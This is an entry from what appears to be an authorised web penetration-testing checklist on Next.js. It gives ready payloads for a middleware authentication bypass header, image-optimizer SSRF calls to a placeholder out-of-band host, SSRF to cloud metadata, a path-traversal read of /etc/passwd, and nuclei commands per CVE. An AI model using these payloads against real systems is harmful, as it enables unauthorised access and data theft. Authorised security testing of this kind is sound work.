<!-- status: done -->
## WEB-TEC-10 · Next.js {#web-tec-10}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Found via** [recon fingerprint](#web-mth-04) · **Checks** 2

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Product focus.** Tech · Next.js (React). Fingerprint: /_next/, NEXT_DATA, x-nextjs headers. Benign proof only.

#### 🔴 **P1** Middleware auth bypass (CVE-2025-29927)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** Next.js with middleware-based auth.

1. Pin the version; if vulnerable, the x-middleware-subrequest header skips middleware auth.
2. Add the header to a protected route and see if it loads.
3. Confirm access to a gated page/route.

~~~~text
PAYLOAD: GET /admin   Header:  x-middleware-subrequest: middleware
~~~~

**Confirm:** A middleware-protected route loads with the header.  
**Escalate:** Auth bypass → protected data/actions.

#### 🟠 **P2** NEXT_DATA / build leakage & SSRF
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** Any Next.js app.

1. Read NEXT_DATA and /_next/data/*.json for props containing secrets/PII.
2. Check image-optimizer (_next/image?url=) for SSRF.
3. Confirm leak / OOB.
4. Version-specific CVEs (confirm with the check — a version match is not proof)
5. Fingerprint the Next.js version (/_next/static, build manifest), then run each check and report only positives. Prove benignly.
6. CVE-2025-29927 — Next.js middleware authorization bypass (crit 9.1)
7. CHECK: request a middleware-protected route with the x-middleware-subrequest bypass header; positive when a protected page returns 200 / the redirect header pattern changes.
8. RUN: nuclei -id CVE-2025-29927 -u <target>
9. CVE-2024-34351 — Next.js SSRF via image optimizer (high 7.5)
10. CHECK: GET /_next/image?w=16&q=10&url=http://<oob>; positive on the OOB HTTP hit + The requested resource isn't a valid image. Affects 13.4.0–14.1.1.
11. RUN: nuclei -id CVE-2024-34351 -u <target>
12. CVE-2026-44578 — Next.js WebSocket upgrade handler SSRF (high 8.6)
13. CHECK: upgrade-handler SSRF to cloud metadata; positive on droplet_id/ami-id/machineType fields in the response.
14. RUN: nuclei -id CVE-2026-44578 -u <target>
15. CVE-2017-16877 / CVE-2018-6184 — old Next.js LFI (/_next/../../../etc/passwd) on < 4.2.3.

~~~~text
PAYLOAD: /_next/image?url=http://YOUR-COLLAB   |   NEXT_DATA props
~~~~

**Confirm:** Secrets in props or image SSRF OOB.  
**Escalate:** Data leak / SSRF.
